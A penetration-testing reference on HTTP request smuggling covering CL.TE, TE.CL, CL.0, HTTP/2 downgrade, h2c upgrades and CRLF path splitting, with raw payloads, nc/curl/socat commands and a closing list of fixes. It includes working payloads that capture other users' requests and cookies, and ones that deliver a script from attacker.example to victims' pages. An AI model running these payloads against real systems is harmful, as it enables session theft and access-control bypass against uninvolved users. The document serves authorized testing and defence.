---
title: HTTP request smuggling — Reference
brand: Web<span>Smuggling</span>
tagline: HTTP request smuggling reference · desync, splitting and tunnels
sub: A proxy and the server behind it share one connection and disagree about where a request ends. What one of them leaves unread is the beginning of the next request for the other
---
A practical reference for testing sites that sit behind a reverse proxy, a load balancer or a
CDN. Use only on systems you are authorized to test: what is left on a shared connection
lands on whoever asks next.

# Workflow

```
1. Is there a front end? The same broken request answered by two different error pages. Server, Via, the look of a 400 and of a 404.
2. Timing first, CL.TE before TE.CL. A request that hangs for seconds, or a 504, is somebody waiting for the rest.
3. Nothing: obfuscate Transfer-Encoding (TE.TE), POST to a file or an error page (CL.0), ask for h2c, try HTTP/2 with a false length, a line break in the path.
4. Confirm with a difference: smuggle a G, or a GET for a page that does not exist, and watch it land on the next ordinary request.
5. Decide what goes inside: a path the front end forbids, a header only it may set, a request that stores what follows, a header that is printed back.
6. Count the bytes. A line break is two. A chunk's size is hexadecimal. The tool must not correct Content-Length.
7. Try it on yourself before a victim. Wrong by one byte looks like a 400, a 405 or a hang on the next request.
8. On a live site, probe by timing and stop there until somebody says go: everything else is somebody's request.
```

# Two readers, one line {#basics}

A front end keeps a few connections open to the back end and sends everybody's requests down
them, one after another. Nothing on the wire separates two requests except each reader's own
idea of where the first one ends: `Content-Length` bytes, or the empty chunk when it says
`Transfer-Encoding: chunked`. With both headers present the standard says chunks win. Not
every program agrees.

| Kind | The front end goes by | The back end goes by | Where the smuggled part travels |
|---|---|---|---|
| CL.TE | `Content-Length` | chunks | After the empty chunk, `0` |
| TE.CL | chunks | `Content-Length` | Inside the first chunk |
| TE.TE | both read chunks | one is made to ignore the header | As CL.TE or TE.CL |
| CL.0 | `Content-Length` | nothing: it never reads the body | The whole body |
| H2.CL, H2.TE | HTTP/2 frames, then rewrites to HTTP/1.1 | a length or a coding the client wrote | The HTTP/2 body |
| h2c | one request that asks to switch protocol | HTTP/2, directly | Everything sent after the switch |
| Splitting | one address with a line break in it | two requests | Inside the address |

Three rules: HTTP/1.1 written by hand, no tool correcting the lengths, and every line break
is `\r\n`, two bytes.

```
( printf 'GET / HTTP/1.1\r\nHost: target.example\r\n\r\n'; sleep 3 ) | nc target.example 80
( printf 'GET / HTTP/1.1\r\nHost: target.example\r\n\r\n'; sleep 3 ) | openssl s_client -quiet -connect target.example:443 -servername target.example
# Burp Repeater: switch off "Update Content-Length", and the protocol to HTTP/1 in the Inspector
# Burp extensions: HTTP Request Smuggler (Launch smuggle probe), Turbo Intruder
```

# Is it there? Timing {#detect}

Timing is the only probe that leaves nothing behind when it is done in this order.

```
POST / HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

| What happens | What it means |
|---|---|
| It hangs, then a 504 or a closed connection | CL.TE. The front end passed four bytes, the back end reads chunks and waits for the rest of one |
| A 400 at once | The front end reads chunks and saw `X` where a size belongs. Try the second probe |
| An ordinary answer | The front end reads chunks and dropped what did not fit, or both go by `Content-Length` |

```
POST / HTTP/1.1
Host: target.example
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

| What happens | What it means |
|---|---|
| It hangs, then a 504 | TE.CL. The front end passed the empty chunk, the back end waits for a sixth byte |
| An ordinary answer | Both read chunks (try TE.TE), or the site is CL.TE and the `X` is now on the line |

That last line is why the order matters: on a CL.TE site the second probe poisons the next
request. Then confirm with a difference, on a quiet path:

```
0

G                                   <- CL.TE: the next request is for "GPOST" or "GGET"

0

GET /nothing-here HTTP/1.1          <- or: the next ordinary request is answered 404
X-Ignore: X
```

| The request that follows is answered | Meaning |
|---|---|
| 404 for a page nobody asked for, `Unrecognized method GPOST`, 405, 501 | It works |
| Somebody else's page | It works and there is live traffic: stop |
| 400 | It arrives but is badly written: two `Host` headers, a length that is short |
| As always | Not this kind, or each request travels on a connection of its own. Repeat ten times |

# CL.TE {#clte}

```
POST / HTTP/1.1
Host: target.example
Content-Length: 37                  <- everything below the blank line, to the last byte
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```

The back end stops at `0`. The rest waits on the line, and the request line of whoever comes
next is glued to `X-Ignore: X` as part of its value. Their headers, cookie included, become
headers of my request. To keep them out, end with a body instead:

```
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

# TE.CL {#tecl}

```
POST / HTTP/1.1
Host: target.example
Content-Length: 4                   <- only the line with the size: "40" and its line break
Transfer-Encoding: chunked

40                                  <- the chunk's length, in hexadecimal
POST /admin HTTP/1.1
Host: localhost
Content-Length: 15                  <- longer than what follows, so the back end waits for more

x=1
0

```

The back end reads four bytes and takes the chunk for the next request. If that request were
complete it would be answered at once, with nobody there to receive the answer. A
`Content-Length` a few bytes longer than what is left (`x=1`, a line break, `0`, two line
breaks: ten bytes) makes it wait and take the missing five from the next request. The last
blank line after `0` must be there.

# TE.TE: a header only one of them understands {#tete}

Both read chunks. Find a spelling one of them does not recognise, add it to each timing
probe and see which probe starts to hang.

```
Transfer-Encoding: xchunked
Transfer-Encoding: chunked, identity
Transfer-Encoding : chunked
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
Transfer-Encoding:[\x0b]chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
 : chunked
Transfer-Encoding: chunked            the header twice, in either order:
Transfer-encoding: cow                one believes the first, the other the last
```

# CL.0: a body nobody reads {#cl0}

A file, a redirect or an error page is answered without a look at the body. If the front end
reuses the connection, the body is the next request. No `Transfer-Encoding` anywhere.

```
POST /static/logo.svg HTTP/1.1
Host: target.example
Content-Length: 32

GET /admin HTTP/1.1
X-Ignore: X
```

Where to look: every file the front page loads, a path that does not exist, a redirect
(`/static` without the slash), `/robots.txt`, `/favicon.ico`. Two requests on one connection
(Repeater: a group, "Send group in sequence, single connection"), or one after the other
through a front end that keeps its connection.

| Behind the proxy | Falls? |
|---|---|
| Python's `http.server` with `protocol_version = "HTTP/1.1"`, Werkzeug 2.1.0 (`app.run`) | Yes |
| nginx in front without `keepalive` in the `upstream` | No: one connection per request |
| No proxy at all, and the victim's own browser reuses the connection | Client-side desync: a page of mine sends the POST with `fetch` |

# HTTP/2 in front, HTTP/1.1 behind {#h2}

HTTP/2 frames carry their own length, so a `content-length` or a `transfer-encoding` header
written by the client is only text. A front end that rewrites the request as HTTP/1.1 and
passes that text on has handed the back end a lie.

```
H2.CL   POST / HTTP/2   content-length: 0             body: GET /admin HTTP/1.1\r\nHost: x\r\nContent-Length: 5\r\n\r\nx=1
H2.TE   POST / HTTP/2   transfer-encoding: chunked    body: 0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X
CRLF    a header "foo" with the value   bar\r\nTransfer-Encoding: chunked     (Burp Inspector: Shift+Enter)
CRLF    in a header's name, in :path, in :method: the same idea where the front end checks less
```

```
printf 'GET /admin HTTP/1.1\r\nHost: localhost\r\nX: y' > c.txt
curl -sk --http2 -H 'Content-Length: 0' --data-binary @c.txt https://target.example/ -o /dev/null --next -sk --http2 https://target.example/
```

Most current proxies count again or answer 400. This lab has no HTTP/2 front end.

# h2c: an upgrade the proxy waves through {#h2c}

```
GET / HTTP/1.1
Host: target.example
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA
Connection: Upgrade, HTTP2-Settings
```

If the proxy passes those headers on and the server answers `101 Switching Protocols`, the
proxy stops reading and only joins the two ends. What follows is HTTP/2 between me and the
back end: no path rules, no authentication, no WAF.

```
curl -s --http2 http://target.example/ http://target.example/admin -w '\n[HTTP/%{http_version} %{http_code}]\n'
# over TLS curl will not ask for it. Strip the TLS locally:
socat TCP-LISTEN:8081,bind=127.0.0.1,fork,reuseaddr OPENSSL:target.example:443,verify=0 &
curl -s --http2 -H 'Host: target.example' http://127.0.0.1:8081/ http://127.0.0.1:8081/admin
# or: python3 h2csmuggler.py -x https://target.example/ https://target.example/admin
```

| Proxy | Passes the upgrade |
|---|---|
| nginx | Only with the WebSocket recipe: `proxy_set_header Upgrade $http_upgrade` and `Connection $http_connection` (or `"upgrade"`) |
| HAProxy before 2.4 | As installed |
| Caddy | As installed, when the server behind is hypercorn |
| Varnish | With `return (pipe)` for `Upgrade` |
| Apache | With `ProxyPass … upgrade=ANY` |

| Server behind | Accepts h2c |
|---|---|
| hypercorn (Quart, FastAPI), lighttpd | As installed |
| Apache | With `Protocols h2c http/1.1` |
| Tomcat, Spring Boot | With HTTP/2 enabled |
| Go | When the code uses `h2c.NewHandler` |
| gunicorn, uvicorn, waitress, Node, PHP, puma | No |

A WebSocket does the same to a proxy that believes a `101` it never saw: `Upgrade: websocket`
with a wrong `Sec-WebSocket-Version` behind Varnish, or a status code I control through an
SSRF behind nginx.

# Only the first request is checked {#state}

Some front ends decide once per connection: they validate the first request (its path, its
`Host`) and send everything after it to the same place. Two requests on one connection, the
first one allowed:

```
GET /public HTTP/1.1
Host: target.example

GET /admin HTTP/1.1
Host: localhost

```

```
curl -s https://target.example/public https://target.example/admin      # curl reuses the connection for the second address
# the server answers "Connection: close" and curl hangs up: both requests in one send, without waiting for the first answer
( printf 'GET /public HTTP/1.1\r\nHost: target.example\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n'; sleep 3 ) | nc target.example 80
```

| In the proxy's code | Try |
|---|---|
| One `recv`, a look at the first request, the whole buffer forwarded | The two requests above in a single send |
| It forces POST or inspects the body | `Content-Length: 1`, one letter, and the second request glued after it |
| `path.startswith("/admin")` | `//admin`, `/./admin`, `/%61dmin` |
| It reads `Content-Length` and never mentions chunks | CL.TE |

# Names with underscores {#underscores}

CGI, and WSGI after it, hand a program its headers as variables: `X-Remote-User` becomes
`HTTP_X_REMOTE_USER`. So does `X_Remote_User`. A proxy that deletes or overwrites the first
has never heard of the second.

```
curl -s https://target.example/admin -H 'X_Real_IP: 127.0.0.1' -H 'X_Forwarded_For: 127.0.0.1' -H 'X_Forwarded_User: admin' -H 'X_Remote_User: admin' -H 'X_Forwarded_Host: localhost'
```

| What the proxy does with the real header | Does mine count? |
|---|---|
| Deletes it and sets nothing | Yes, behind `wsgiref`, old gunicorn (20.0), cheroot (CherryPy), puma, `php -S` |
| Adds its own after mine | Where the server joins them as `mine,theirs` and the application takes the first |
| The proxy is nginx | No: it drops names with underscores unless `underscores_in_headers on` |
| Behind: current gunicorn, waitress, Werkzeug 3, PHP-FPM | No |

A relative: a header named in `Connection` is deleted by a proxy that follows the standard.
`Connection: close, X-Real-IP` can remove the header the back end trusts, and what it falls
back to is the address of the proxy.

# What to put inside {#inside}

| What I see | What I smuggle |
|---|---|
| `/admin` is refused by the front end | A request for it |
| The panel wants `localhost`, or a header I do not know | `Host: localhost`. Then read what the front end adds |
| A comment, a profile, a search that keeps or prints what I send, and other users | A request that stores or prints what follows it |
| `User-Agent` or another header printed in a page | That page, with a script in the header |
| Users sign in all the time | A complete request: the queue of answers |
| `/static` redirects using my `Host` | The page's script, redirected to my server |
| `X-Cache`, `Age` | The answer to my request, kept by the cache under their address |

# Reading what the front end adds {#rewriting}

The front end adds headers I never see: the client's address, a user, an internal token. A
page that prints what it is sent shows them, if the request it prints is the next customer's.

```
0

POST /search HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400                 <- much longer than "q="

q=
```

Then an ordinary request of mine, long enough to fill the 400 bytes: give it a body of
padding. The search page comes back with that request inside, as the back end received it.
Too short a length cuts the list of headers. Too long and the back end waits for bytes that
never come.

Then smuggle again with my own copy of the header. It goes before the header that swallows
the next request line: most programs believe the first copy.

```
0

GET /admin HTTP/1.1
X-Internal-Role: admin
X-Ignore: X
```

# Capturing somebody else's request {#capture}

The same idea with a field that is stored: a comment, a display name, a note.

```
0

POST /post/comment HTTP/1.1
Cookie: session=MINE
Content-Type: application/x-www-form-urlencoded
Content-Length: 900

csrf=MINE&postId=1&name=a&comment=
```

The field that keeps the text goes last. The next request on the line, whoever makes it,
becomes the comment: request line, headers and cookies, `HttpOnly` ones included.

| What I get | Fix |
|---|---|
| The request stops before `Cookie:` | A longer `Content-Length` |
| Nothing is stored, the victim gets an error | Shorter: the back end waited for more than the request had |
| It stops at an `&` | A form field ends there. That is all this field can hold |
| My own request is what was captured | I asked for something before the victim did |

# Delivering a header to a victim {#deliver}

A page prints `User-Agent`, `Referer` or `X-Forwarded-For` without escaping. Nobody can make
a victim's browser send those, so alone it is worth nothing. Smuggled, the request is mine
and the answer is theirs:

```
0

GET /page HTTP/1.1
User-Agent: "><script src=//attacker.example/x.js></script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

No click and no link: whoever asks for anything next is handed that page. The same works
for a redirect built from `Host` (`GET /static HTTP/1.1` with `Host: attacker.example`):
smuggle it in front of a victim's request for a script and their page loads mine.

# The queue of answers {#queue}

A smuggled request that is complete gets an answer of its own. The front end now has one
answer more than it has questions and hands each customer the answer meant for the one
before. Keep asking and collect: pages of other users, `Set-Cookie` from somebody's sign-in.

```
0

GET /anything HTTP/1.1
Host: target.example

```

It needs a front end that does not notice an answer nobody asked for. The counter of this
lab hangs up on a line that has one, so it does not work here.

# A line break in the address {#splitting}

nginx keeps the decoded path in `$uri`. Written into the request it sends on, as in
`proxy_pass http://app$uri;`, a `%0d%0a` of mine arrives as a real line break, in a current
nginx and whatever stands behind it.

```
curl -s -o /dev/null -w '%{http_code}\n' 'https://target.example/%20HTTP/1.1%0d%0aX:%20y'      # the front page instead of a 404: yes
curl -s -D- -o /dev/null 'https://target.example/zqx%0d%0aX-Zqx:%20yes' | grep -i x-zqx          # in the answer: it is a redirect, "return 302 …$uri"
```

What the back end receives, decoded. The first request is the one nginx thinks it sent, and
what nginx wrote after my address becomes a third:

```
GET /zqx HTTP/1.1
Host: localhost

POST /admin/delete HTTP/1.1
Host: localhost
X-Real-IP: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

username=carlosGET /zqx HTTP/1.0
Host: app
X-Real-IP: 203.0.113.9
```

In the address every blank is `%20` and every line break `%0d%0a`. Only the first answer
comes back, so check the effect some other way. To change only the headers of an allowed
request, stop after the first blank line: mine come first.

| Where else | |
|---|---|
| Apache 2.4.0 to 2.4.55 (CVE-2023-25690) | `RewriteRule "^/x/(.*)" "http://app/?id=$1" [P]`: the same, through the captured group |
| An SSRF through an old HTTP client (Node 8, old `urllib`) | A line break in the URL the application fetches for me |
| `$document_uri`, `$uri` in `rewrite`, `return`, `proxy_set_header` | Same variable, same problem. `$request_uri` is not decoded |

# With the configuration or the code in hand {#config}

| I read | I try |
|---|---|
| `proxy_set_header Upgrade $http_upgrade;` in front of hypercorn, Go, Tomcat | h2c |
| `proxy_pass http://app$uri`, `rewrite ^ $uri` | A line break in the path |
| `keepalive 8;` in an `upstream`, and a back end that serves files or errors itself | CL.0 |
| `proxy_set_header X-Real-IP $remote_addr;` and a WSGI or CGI program behind | The same name with underscores |
| `http-reuse always` (HAProxy), any pool of upstream connections | Everything here needs it. Without reuse there is no next request |
| A proxy written in the application's own language | Two requests in one send, CL.TE, the path spelled another way |
| A product and a version | Its advisories for "request smuggling": HAProxy before 2.0.6 (`\x0b` before `chunked`), HAProxy 2.0 to 2.5 (CVE-2021-40346), gunicorn before 22 (CVE-2024-1135), Go before 1.13.1 (a blank before the colon) |

# Fixes

```
# one reader's rules for both: the front end normalises a request, or refuses it
- reject a request with both Content-Length and Transfer-Encoding, with either of them twice, or with a Transfer-Encoding that is not exactly "chunked"
- reject header names with blanks, underscores or control characters. Do not pass them on
- HTTP/2 all the way to the back end. If it must be downgraded, the front end writes the length itself
# the back end
- read or discard the whole body of every request before the next one, also for files, redirects and errors. Close the connection after a bad request
- do not trust a header because "only the proxy sets it": check where the connection comes from
# the configuration
- nginx: $request_uri, never $uri, in anything sent upstream. No Upgrade passed on where there is no WebSocket
- no connection reuse towards a back end that cannot be fixed
```
